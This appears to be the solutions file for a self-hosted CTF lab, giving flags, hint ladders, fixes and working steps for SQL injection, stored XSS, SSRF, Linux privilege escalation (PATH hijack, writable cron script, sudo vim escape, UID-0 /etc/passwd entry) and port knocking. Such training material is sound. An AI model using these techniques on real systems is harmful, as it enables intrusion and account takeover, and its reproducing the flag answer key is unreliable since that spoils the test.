# Proxmox CTF Lab — Solutions

> **Full spoilers.** Every flag value, a hint ladder and a working method for each. If you want the challenge, close this and use [README.md](README.md) instead. This is the answer key and the "I'm genuinely stuck" reference.

All flags follow `FLAG{...}`. Submit them at the scoreboard, `http://192.168.10.215/`.

**Flag summary (13 flags / 2600 points):**

| # | Target | Flag | Diff | Pts | Technique |
|---|---|---|---|---|---|
| 1 | 211 web | `FLAG{dwv_51svohcru_4axvfp_end1}` | Easy | 100 | OWASP A03:2021 |
| 2 | 211 web | `FLAG{rtpztv_rv9_rvxx19_03yfz}` | Medium | 200 | OWASP A03:2021, T1539 |
| 3 | 211 web | `FLAG{qvyv_m8ejdee1_jp7szk7_a7euz}` | Hard | 300 | OWASP A10:2021 |
| 4 | 212 privesc | `FLAG{su1d_b1n4ry_3xpl01t_ez}` | Easy | 100 | T1574.007 |
| 5 | 212 privesc | `FLAG{cr0n_j0b_wr1t4bl3_scr1pt}` | Medium | 200 | T1053.003 |
| 6 | 212 privesc | `FLAG{sud0_m1sc0nf1g_v1m_sh3ll}` | Medium | 200 | T1548.003 |
| 7 | 212 privesc | `FLAG{p4sswd_wr1t4bl3_r00t_4cc3ss}` | Hard | 300 | T1136.001 |
| 8 | 213 forensics | `FLAG{b4s3_s1xty_f0ur_d3c0d3d}` | Easy | 100 | T1140 |
| 9 | 213 forensics | `FLAG{h1dd3n_1n_pl41n_s1ght}` | Medium | 200 | T1027.003 |
| 10 | 213 forensics | `FLAG{l0g_4n4lys1s_x0r_m4st3r}` | Hard | 300 | T1041, T1027 |
| 11 | 214 network | `FLAG{4n0nym0us_ftp_l00t}` | Easy | 100 | T1078 |
| 12 | 214 network | `FLAG{h1dd3n_p0rt_s3rv1c3}` | Medium | 200 | T1552.001 |
| 13 | 214 network | `FLAG{p0rt_kn0ck_s3cr3t_d00r}` | Hard | 300 | T1205.001 |

## How the hint ladder works

Each flag has four hints, each costing a share of that flag's points, **cumulative** (taking H3 means you paid for H1 and H2 as well, so H3 costs 35% in total, not 10 + 20 + 35):

| Hint | Content | Cost | Easy 100 | Medium 200 | Hard 300 |
|---|---|---|---|---|---|
| H1 | Method nudge: which technique family, what question to ask. Never names an artefact | 10% | 10 | 20 | 30 |
| H2 | Evidence pointer: where to look (a service, a directory class, a log) without the artefact | 20% | 20 | 40 | 60 |
| H3 | Narrow scope: the exact object to inspect and what is odd about it | 35% | 35 | 70 | 105 |
| H4 | Reveal the step: what to do at the stuck step, in words | 60% | 60 | 120 | 180 |
| Flag value | Only on an outright ask, after a warning | 100% | 100 | 200 | 300 |

The scoreboard has no hint accounting; the coach keeps the ledger (`ctf-lab-coach` skill, COACH mode). The Cost column in each ladder below is the cumulative point cost. Each flag gives its ladder first, then the intended path with the evidence every step produces, then the real-world fix.

---

## CT 211 — Web Exploitation (`http://192.168.10.211/`)

The app is "MegaCorp." Home page links to a login form, a guestbook, and a URL-preview tool. `robots.txt` hints at an internal health check on `localhost:9999`.

Three exercises. The web app and the internal service run as separate low-privilege accounts, and the database, the cookie file and the internal flag file are each readable only by their own service, so reading files through the app does not shortcut anything (the preview tool only fetches http/https, see Flag 3). One known overlap: the admin cookie is handed out at admin login, so the SQL injection bypass in Flag 1 also yields Flag 2 (there is no admin bot to steal a cookie from). Playtesters may take that route; it is accepted.

### Flag 1 — SQL Injection (Easy, 100) → `FLAG{dwv_51svohcru_4axvfp_end1}`

**Technique:** OWASP A03:2021 Injection (T1190).

| Hint | Text | Cost |
|---|---|---|
| H1 | A login form is a question you ask a database. What happens if your input becomes part of the question rather than just the answer? | 10 |
| H2 | Send odd punctuation in the login fields and compare the response with an ordinary wrong password. A different behaviour tells you something. | 20 |
| H3 | A single quote in the username field breaks the query (a generic error instead of "invalid username or password"). The users table has four columns. | 35 |
| H4 | Close the quote and comment out the rest to get in as admin. To read other users' data, append a UNION SELECT over the four columns of the users table, and put the column you want to read in the position the app prints back to you (look at what the page greets you with after login). | 60 |

Intended path:

1. Submit `'` as the username. Evidence: the page shows a generic processing error rather than the normal "Invalid username or password", so the input reaches the SQL string.
2. Auth bypass: username `admin' --`, any password. Evidence: you land on the dashboard as `admin`.
3. Dump the table. The flag is the *password* of a seeded `flag_reader` user. In the username field (password anything):

```
' UNION SELECT 1,password,'x','user' FROM users WHERE username='flag_reader' --
```

Evidence: the four-column UNION is accepted (the `users` table is id, username, password, role) and you are signed in. The app only echoes back the second column of the first row (the session `username`, shown as "Welcome, ..." on the dashboard), so the value you want to read has to sit in that slot: the payload puts `password` there and filters to the `flag_reader` row. The naive `1,username,password,role` order is also accepted but only shows usernames (the first row is `admin`), never a password.

The `flag_reader` password is `FLAG{dwv_51svohcru_4axvfp_end1}`. (Seeded users: `admin:SuperSecretAdm1n!`, `user1:password123`, `jsmith:Welcome2024!`, `flag_reader:FLAG{dwv_51svohcru_4axvfp_end1}`.)

**Real-world fix:** parameterised queries (bound parameters), never string formatting; a least-privilege DB account; hash passwords rather than storing them in clear.

### Flag 2 — Stored XSS / cookie theft (Medium, 200) → `FLAG{rtpztv_rv9_rvxx19_03yfz}`

**Technique:** OWASP A03:2021 Injection (cross-site scripting), T1539 Steal Web Session Cookie.

| Hint | Text | Cost |
|---|---|---|
| H1 | Anything a site stores and later shows to other people is a place where your input becomes someone else's code. Which feature stores what you type? | 20 |
| H2 | Post something with markup in it and look at how the page renders it. Then look at which cookies the browser holds after you log in as different users, and what protects them. | 40 |
| H3 | The guestbook renders messages unescaped, and the `admin_token` cookie set at admin login is not HttpOnly, so script on the page can read it. | 70 |
| H4 | Post a script that reads `document.cookie` into something visible, then load the guestbook while holding an admin session (get one with the Flag 1 bypass). The cookie value is the flag. | 120 |

Intended path:

1. Post a harmless `<b>test</b>` in the guestbook. Evidence: it renders bold, so the message is not escaped.
2. Log in as admin (the Flag 1 bypass works). Evidence: the browser's storage shows an `admin_token` cookie without the HttpOnly flag.
3. Post a payload and load the page in the admin session:

```html
<script>document.title=document.cookie</script>
```

Evidence: the tab title now shows the cookie, including `admin_token=FLAG{rtpztv_rv9_rvxx19_03yfz}`. You can also read the cookie in dev-tools directly after the admin login.

Note: there is no simulated admin visitor, so a stored payload only ever runs in your own browser. The exercise demonstrates the sink and the non-HttpOnly cookie; the flag is the value of that cookie.

**Real-world fix:** contextual output escaping (or a CSP that forbids inline script); `HttpOnly`, `Secure` and `SameSite` on session cookies; input sanitisation as defence in depth.

### Flag 3 — SSRF (Hard, 300) → `FLAG{qvyv_m8ejdee1_jp7szk7_a7euz}`

**Technique:** OWASP A10:2021 Server-Side Request Forgery.

| Hint | Text | Cost |
|---|---|---|
| H1 | If a server fetches things for you, whose network position are you borrowing? Which features take a URL? | 30 |
| H2 | Read the file a site publishes for crawlers, and note which features take a URL as input. | 60 |
| H3 | `robots.txt` mentions an internal service on the loopback interface. The URL-preview tool is the only way to make the server talk to it. Only web URLs are fetched, so think of web paths on that service. | 105 |
| H4 | Ask the preview tool for the internal service's `/health` first to confirm it answers, then for its `/secret` path. | 180 |

Intended path:

1. Read `robots.txt`. Evidence: a comment pointing at an internal health check on `http://localhost:9999/health`.
2. Use the preview tool with a normal URL. Evidence: the server fetches it and the body is rendered on the page, so the request comes from the server.
3. Try the internal health URL:

```
http://192.168.10.211/preview?url=http://localhost:9999/health
```

Evidence: a JSON body naming `megacorp-internal-api`. The service root lists its endpoints, `/health` and `/secret`.
4. Ask for `/secret`:

```
http://192.168.10.211/preview?url=http://localhost:9999/secret
```

The page returns `FLAG{qvyv_m8ejdee1_jp7szk7_a7euz}`. The internal service listens on `127.0.0.1:9999` only, so the SSRF is what lets you reach it.

What no longer works: `file://` and other non-web schemes are refused ("Only http and https URLs are supported"), and the internal flag file belongs to the internal service's own account and is not readable by the web app. The old `file:///etc/...` shortcut is closed on purpose; the exercise is reaching an internal service, not reading local files. Alternative IPv4 loopback spellings (`127.0.0.1`, `localhost`, `0x7f000001`) work too, because the destination host is deliberately unrestricted. `[::1]` does not: the internal service binds IPv4 loopback only.

**Real-world fix:** allowlist outbound destinations (not a denylist), re-check the resolved IP after DNS and after every redirect, block loopback and link-local ranges, run the fetcher in a segment without access to internal services, and require authentication on internal APIs.

---

## CT 212 — Linux Privilege Escalation (`ssh ctfplayer@192.168.10.212`, pw `ctfplayer123`)

Four independent misconfigurations. **Each path yields only its own flag**: every flag file is owned by its own account (mode 0400, under `/var/lib/<account>/`, and `/root` for the last), and the first three paths make you that service account, not root. Only the Hard path reaches root, and root then reads all four. The first three exercises need no ordering, and every misconfiguration is open from the first login. Start with the basics: `sudo -l`, `find / -perm -4000 -type f 2>/dev/null`, `cat /etc/crontab; ls -la /opt /etc/cron*`, `ls -la /etc/passwd`. The `README.txt` in the home directory carries generic hints that cost nothing.

There is no answer file and no copy of the setup script readable by the player; the only way to a flag is its misconfiguration.

> **Red herrings:** `/usr/local/bin/sysinfo` and `/usr/local/bin/healthcheck` are SUID-root but harmless (no exploitable behaviour). Files under `/tmp` (`credentials.bak`, `.secret_notes.txt`, `.cache/session_token`) are decoys. Standard SUID binaries (`passwd`, `su`, etc.) are not the way in.

### Flag 4 — SUID binary / PATH hijack (Easy, 100) → `FLAG{su1d_b1n4ry_3xpl01t_ez}`

**Technique:** T1574.007 Path Interception by PATH Environment Variable (with T1548.001 Setuid and Setgid).

| Hint | Text | Cost |
|---|---|---|
| H1 | Some programs run with the identity of their owner, not yours. Which programs on this box do that, and how do they find the tools they call? | 10 |
| H2 | Enumerate files with the setuid permission bit and look at the ones in a local-software directory rather than the system ones. | 20 |
| H3 | One setuid binary in `/usr/local/bin` prints a log by calling a standard command without a full path. Look at its strings or trace its calls. | 35 |
| H4 | Put your own executable with that command's name in a directory you control, put that directory first in `PATH`, and run the binary. It is owned by a service account, not root, so the flag you can read is that account's. | 60 |

Intended path:

1. `find / -perm -4000 -type f 2>/dev/null`. Evidence: `/usr/local/bin/statuscheck` is SUID and owned by `statsvc` (not root); `sysinfo` and `healthcheck` are decoys.
2. `strings /usr/local/bin/statuscheck` (or `ltrace`). Evidence: it runs `cat /var/log/status.log` through `system()`, with `cat` unqualified.
3. Hijack `PATH`. Call the real cat by absolute path inside the fake one, otherwise it calls itself forever:

```bash
cd /tmp
printf '#!/bin/bash\n/bin/cat /var/lib/statsvc/flag1.txt\n' > cat
chmod +x cat
PATH=/tmp:$PATH /usr/local/bin/statuscheck
```

Evidence: `statuscheck` runs your `cat` as `statsvc` (the binary keeps real and effective uid equal, so the shell does not drop it) and the output is `FLAG{su1d_b1n4ry_3xpl01t_ez}`. That account cannot read the other three flags.

**Real-world fix:** call binaries by absolute path or `execve` directly (no `system()`), drop privileges before spawning anything, avoid SUID where a service or capability will do, and sanitise the environment (`PATH`) in privileged programs.

### Flag 5 — Writable cron script (Medium, 200) → `FLAG{cr0n_j0b_wr1t4bl3_scr1pt}`

**Technique:** T1053.003 Scheduled Task/Job: Cron.

| Hint | Text | Cost |
|---|---|---|
| H1 | Scheduled jobs run later, as someone else. Who decides what they run, and who can change it? | 20 |
| H2 | Look at the system-wide schedule and at the locations of the scripts it points at. Check permissions, not just contents. | 40 |
| H3 | `/etc/crontab` runs a script from `/opt/scripts` every two minutes under a service account. The script itself is writable by everyone. | 70 |
| H4 | Append a command to that script that copies the service account's flag somewhere you can read, make the copy readable, and wait for the next run. | 120 |

Intended path:

1. `cat /etc/crontab`. Evidence: `*/2 * * * * bkpsvc /bin/bash /opt/scripts/backup.sh`, a job as `bkpsvc` every two minutes.
2. `ls -la /opt/scripts/backup.sh`. Evidence: mode `-rwxrwxrwx`, world-writable.
3. Append a payload and wait up to two minutes:

```bash
echo '/bin/cat /var/lib/bkpsvc/flag2.txt > /tmp/f2; chmod 644 /tmp/f2' >> /opt/scripts/backup.sh
# wait up to 2 min
cat /tmp/f2
```

Evidence: `/tmp/f2` appears owned by `bkpsvc` and contains `FLAG{cr0n_j0b_wr1t4bl3_scr1pt}`. The job runs as `bkpsvc`, not root, so this path yields only that account's flag.

**Real-world fix:** owner-only write permission on anything a scheduler executes (and its directory), run jobs as a dedicated least-privilege account, and monitor the integrity of scheduled scripts.

### Flag 6 — Sudo misconfiguration / vim escape (Medium, 200) → `FLAG{sud0_m1sc0nf1g_v1m_sh3ll}`

**Technique:** T1548.003 Sudo and Sudo Caching (GTFOBins-style escape).

| Hint | Text | Cost |
|---|---|---|
| H1 | What are you allowed to run as someone else, and can any allowed program do more than its name suggests? | 20 |
| H2 | Ask the system what your account may run with elevated rights, and note exactly which user it names. | 40 |
| H3 | Your account may run the `vim` editor on one named log file as a service account, without a password. The target user is not root. | 70 |
| H4 | Run it as that user (you must name them), and use vim's ability to run a command or read a file to get at that account's flag. | 120 |

Intended path:

1. `sudo -l`. Evidence: `(appsvc) NOPASSWD: /usr/bin/vim /var/log/app.log`. The runas user is `appsvc`, so plain `sudo vim` is refused; you need `-u appsvc`.
2. Escape from vim, which can spawn commands (GTFOBins):

```bash
sudo -u appsvc /usr/bin/vim /var/log/app.log
# inside vim:
:!/bin/cat /var/lib/appsvc/flag3.txt
# or read it into the buffer:  :r /var/lib/appsvc/flag3.txt
```

Evidence: the command output or the line read into the buffer is `FLAG{sud0_m1sc0nf1g_v1m_sh3ll}`. You are `appsvc`, not root, and that account reads only its own flag.

**Real-world fix:** never sudo-allow editors, pagers or interpreters (anything with a shell escape); use `sudoedit` for file edits, restrict the runas user and arguments, and review sudoers with GTFOBins in hand.

### Flag 7 — Writable /etc/passwd (Hard, 300) → `FLAG{p4sswd_wr1t4bl3_r00t_4cc3ss}`

**Technique:** T1136.001 Create Account: Local Account (writable account database; related T1098).

| Hint | Text | Cost |
|---|---|---|
| H1 | The system decides who you are from a database of accounts. What if you could edit that database? | 30 |
| H2 | Check the permissions and group of the core account files, not just the one holding the hashes. | 60 |
| H3 | `/etc/passwd` is group-writable by your own group. A hash in the password field of an entry is honoured by login programs. | 105 |
| H4 | Generate a password hash, append a new entry with UID 0 and that hash in the password field, switch to it, and read the root-owned flag. | 180 |

Intended path:

1. `ls -la /etc/passwd`. Evidence: `-rw-rw-r-- root ctfplayer`, writable by your group.
2. Build an account entry and add it:

```bash
openssl passwd -1 -salt xx pass123        # -> $1$xx$...
# append a UID-0 entry, hash in the passwd field:
echo 'hacker:$1$xx$<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker    # password: pass123  -> root
cat /root/flag4.txt
```

Evidence: `id` reports uid 0 and `/root/flag4.txt` is readable: `FLAG{p4sswd_wr1t4bl3_r00t_4cc3ss}`. This is the only path that reaches root, so root can now also read the other three flags (intended).

**Real-world fix:** `/etc/passwd` 0644 root:root (and `/etc/shadow` 0640), alert on any change to the account files (auditd/FIM), and monitor local account creation.

---

## CT 213 — Crypto & Forensics (`ssh analyst@192.168.10.213`, pw `analyst2024`)

Work the `~/evidence/` directory; `~/tools/` has helpers. The hint files in the container are free by design (no point cost); the ladders below are for the coach ledger.

> **Red herrings:** `network_capture.pcap` (corrupted-data decoy), `confidential_backup.zip` (password `redherring`, decoy contents), `encrypted_data.b64` (decoy). Don't sink time into these.

### Flag 8 — Base64 chain (Easy, 100) → `FLAG{b4s3_s1xty_f0ur_d3c0d3d}`

**Technique:** T1140 Deobfuscate/Decode Files or Information.

| Hint | Text | Cost |
|---|---|---|
| H1 | Encoding is not encryption. If a message looks like random letters and digits, ask which reversible transform produced it, and whether it was applied once. | 10 |
| H2 | One of the evidence files is a text message rather than a binary. Read it in full, header and body. | 20 |
| H3 | The message has a short header and then one long token made only of letters, digits, `+`, `/` and `=`. | 35 |
| H4 | Decode that token with base64; if the result still looks like base64, decode again. It takes three passes. | 60 |

Intended path:

1. `cat ~/evidence/encoded_message.txt`. Evidence: an intercepted-communication header followed by a blob whose alphabet and `=` padding mark it as base64.
2. Isolate the blob and decode it repeatedly:

```bash
cd ~/evidence
echo '<blob>' | base64 -d | base64 -d | base64 -d
```

Evidence: each pass produces another base64-looking string until the third, which is plaintext ending in `FLAG{b4s3_s1xty_f0ur_d3c0d3d}`.

**Real-world fix:** encoding hides nothing; use real encryption for confidentiality, and treat nested encoding in traffic as an indicator when hunting obfuscated payloads.

### Flag 9 — Steganography (Medium, 200) → `FLAG{h1dd3n_1n_pl41n_s1ght}`

**Technique:** T1027.003 Obfuscated Files or Information: Steganography.

| Hint | Text | Cost |
|---|---|---|
| H1 | A file can be valid for its viewer and still carry extra bytes. How would you tell what a file contains beyond what it shows? | 20 |
| H2 | One of the evidence files is an image. Look at its structure rather than the picture. | 40 |
| H3 | The PNG has data after its end-of-image marker (the `IEND` chunk). Readers stop at `IEND` and ignore the rest. | 70 |
| H4 | Read the printable strings of the PNG, or dump the last bytes of the file, and find the flag-shaped text after `IEND`. | 120 |

Intended path:

1. `file ~/evidence/company_logo.png`. Evidence: a valid PNG.
2. Inspect the tail:

```bash
strings ~/evidence/company_logo.png | grep -i flag
# or inspect the tail:
xxd ~/evidence/company_logo.png | tail -20
```

Evidence: after the `IEND` chunk and its CRC there is readable text, `FLAG{h1dd3n_1n_pl41n_s1ght}`.

**Real-world fix:** the image still opens, so the defence is detection and sanitising: re-encode untrusted uploads (rebuilding from pixels drops trailers) and inspect egress for unexpectedly large media.

### Flag 10 — Log analysis + XOR (Hard, 300) → `FLAG{l0g_4n4lys1s_x0r_m4st3r}`

**Technique:** T1041 Exfiltration Over C2 Channel, with T1027 Obfuscated Files or Information (XOR).

| Hint | Text | Cost |
|---|---|---|
| H1 | In a log, one client behaves differently from the rest. Work out who, what they were sending out, and where the secret that decodes it could be hiding. | 30 |
| H2 | Look at the web server access log. Count requests per client and look at what the unusual one asks for and what it says about itself. | 60 |
| H3 | One client repeatedly calls an API path with a hex payload in a query parameter, and its `User-Agent` string carries a key. Order of requests matters. | 105 |
| H4 | Concatenate the hex chunks in request order, take the key from the User-Agent, and decrypt with the helper in `~/tools/`. | 180 |

Intended path:

1. Count clients in `~/evidence/access.log`. Evidence: client `10.0.0.237` makes repeated requests to `/api/exfil?data=<hex>`.
2. Extract every `data=` hex chunk in request order and concatenate:

```bash
grep '10.0.0.237' ~/evidence/access.log | grep -oP '(?<=data=)[0-9a-fA-F]+' | tr -d '\n'
```

3. Read the same client's `User-Agent`: `Mozilla/5.0 (XOR-KEY: s3cr3t)`. Evidence: the key is `s3cr3t`.
4. Decrypt with the provided helper:

```bash
python3 ~/tools/xor_decrypt.py <concatenated-hex> s3cr3t
```

Output: `FLAG{l0g_4n4lys1s_x0r_m4st3r}`.

**Real-world fix:** detect exfiltration by volume, rare paths and odd User-Agents at the proxy/WAF; apply egress filtering; never rely on XOR or a key in a header for secrecy.

---

## CT 214 — Network Recon (`192.168.10.214`, no creds)

A single chain: each stage unlocks the next. Start with a full scan:

```bash
nmap -sV -p- 192.168.10.214
# open: 21 (FTP), 22 (SSH), 31337 (custom); 2222 is dropped by the firewall (shows filtered or not at all) until a knock opens it
```

### Flag 11 — Anonymous FTP (Easy, 100) → `FLAG{4n0nym0us_ftp_l00t}`

**Technique:** T1078 Valid Accounts (anonymous access); OWASP A05:2021 Security Misconfiguration.

| Hint | Text | Cost |
|---|---|---|
| H1 | Some services let anyone in by design. Which of the open ports would, and what would you try as credentials? | 10 |
| H2 | Look at what the file-transfer service shows an unauthenticated visitor, including entries that start with a dot. | 20 |
| H3 | The FTP server allows anonymous login. A hidden directory under the public area holds a credentials file. | 35 |
| H4 | Log in as `anonymous` with any password, list the public directory including dotfiles, and open the file in the hidden directory. Also collect the other files you find; you will need them. | 60 |

Intended path:

1. Scan. Evidence: port 21 open with an FTP banner.
2. Log in and explore:

```bash
ftp 192.168.10.214        # user: anonymous, pass: anything
# get readme.txt, notes.txt, backup_old.tar.gz
# then look in pub/.hidden/
```

Evidence: `pub/.hidden/credentials.txt` contains `FLAG{4n0nym0us_ftp_l00t}`. Keep `notes.txt` (hints the knock sequence) and `backup_old.tar.gz` (holds the token for Flag 12).

**Real-world fix:** disable anonymous FTP (or isolate it read-only with only public content), keep secrets out of public trees, prefer SFTP.

### Flag 12 — Hidden service on 31337 (Medium, 200) → `FLAG{h1dd3n_p0rt_s3rv1c3}`

**Technique:** T1552.001 Unsecured Credentials: Credentials In Files (with T1046 Network Service Discovery).

| Hint | Text | Cost |
|---|---|---|
| H1 | An unfamiliar service wants something. Where might its secret have been left lying around from earlier steps? | 20 |
| H2 | Go back to what you collected from the file-transfer step and look inside what you downloaded, then talk to the unknown open port directly. | 40 |
| H3 | The archive from FTP contains an auth token; port 31337 is a plain-text debug console that takes a command plus that token. | 70 |
| H4 | Connect with netcat, type `help` to see the command syntax, then run the `debug` command with the token. | 120 |

Intended path:

1. `tar xzf backup_old.tar.gz`. Evidence: `megacorp-config/debug_console.conf` has an `auth_token = ...` line under `[auth]` and names the service port (31337).
2. Connect and read the prompt:

```bash
nc 192.168.10.214 31337
help
debug MEGACORP-2024
```

Evidence: `help` lists the commands; `debug` accepts the token and the console returns `FLAG{h1dd3n_p0rt_s3rv1c3}`.

**Real-world fix:** no credentials in backups or archives on public shares, authenticate debug interfaces properly and bind them to localhost, rotate any token that has been exposed.

### Flag 13 — Port knocking + SSH backdoor (Hard, 300) → `FLAG{p0rt_kn0ck_s3cr3t_d00r}`

**Technique:** T1205.001 Traffic Signaling: Port Knocking.

| Hint | Text | Cost |
|---|---|---|
| H1 | A port can stay closed until the right sequence of connection attempts opens it, and then only for a short time. What would be left lying around as a clue to the sequence? | 30 |
| H2 | Reread the text you collected earlier for a sequence of numbers, and check whether new ports appear after you touch ports in order. | 60 |
| H3 | The notes give the knock sequence as three ports (thousands). A successful knock opens one extra SSH port for 30 seconds from your IP. | 105 |
| H4 | Touch the three ports in order, then connect straight to the new SSH port and log in as the backdoor account. Be quick; the window is short. | 180 |

Intended path:

1. `notes.txt` hints at the knock sequence "7-8-9 (thousands)" and (since 2026-12-01) names the maintenance login `backdoor`, with a riddle for its temp password: what you do at a door, twice, in l33t, joined with an underscore. Evidence: three port numbers, an account name and a password riddle.
2. Knock, then connect within the window:

```bash
for p in 7000 8000 9000; do nmap -Pn --max-retries 0 -p $p 192.168.10.214; done
# (or: knock 192.168.10.214 7000 8000 9000)
ssh backdoor@192.168.10.214 -p 2222      # password: kn0ck_kn0ck
cat ~/flag.txt
```

Evidence: a rescan now shows port 2222 open; the login works and `~/flag.txt` holds `FLAG{p0rt_kn0ck_s3cr3t_d00r}`. The window is 30 seconds, so re-knock if it closes. knockd inserts an iptables ACCEPT rule for your source IP (sequence `7000,8000,9000` opens, `9000,8000,7000` closes).

Note: the firewall has no established-connection rule, so an open SSH session is cut off when the 30-second window closes too: read the flag at once, or run `ssh ... 'cat ~/flag.txt'` in one shot.

**Real-world fix:** knocking is obscurity, not authentication: use key-only SSH behind a VPN or bastion, remove unknown accounts, and alert on knock-like scan patterns.

---

## Resetting after you've solved one

Reading this file spends a challenge. To try one cleanly again, re-arm just that box from the Proxmox host:

```bash
CTF_ASSUME_YES=1 bash /root/ctf/deploy.sh reset privesc
```

Flags are regenerated identically (they're fixed strings), but any changes you made — appended cron payloads, added passwd entries, opened knock windows — are wiped and the challenge is pristine again. A challenge reset does not touch the scoreboard; its `/reset` endpoint needs the admin token stored on CT 215 and deletes every capture.

## Playtest notes

- **Flag 9 (Stego) may be Easy rather than Medium** under the difficulty rubric (one step, one well-known technique, a `strings` one-liner). It stays at Medium 200 for now; changing a tier is Gavin's decision and would change the 2600-point total.
- **CT 213's hint files are free by design**; they carry no point cost, so hint accounting applies only to the ladders in this file.
- The Flag 1 bypass also yields Flag 2 (there is no admin bot); accepted, see Flag 2.
- **Flag 13 evidence gap: FIXED 2026-12-01** (Gavin's decision). `notes.txt` now names the `backdoor` login and gives a riddle for its password, so no step is a blind guess. Pushed live to CT 214 in place (`notes.txt` only; snapshot `pre_notes_20261201_194628`). Playtest: check that the riddle is solvable without being a giveaway.
- **Flag 7 (writable `/etc/passwd`) may be Easy or Medium rather than Hard** under the rubric (one step, well-known technique); tier unchanged pending Gavin's decision, like Flag 9.
- `openssl` (used in Flag 7's hash command) is not in the CT 212 package list, but it is present on the live box (checked 2026-12-01: OpenSSL 3.0.20 7 Apr 2026 (Library: OpenSSL 3.0.20 7 Apr 2026)). Add it to the package list if a rebuild ever drops it.
- No blind playtest of the 2026-11-28 changes has been run against the live lab yet: times, hints used and shortcuts found are still to be recorded.
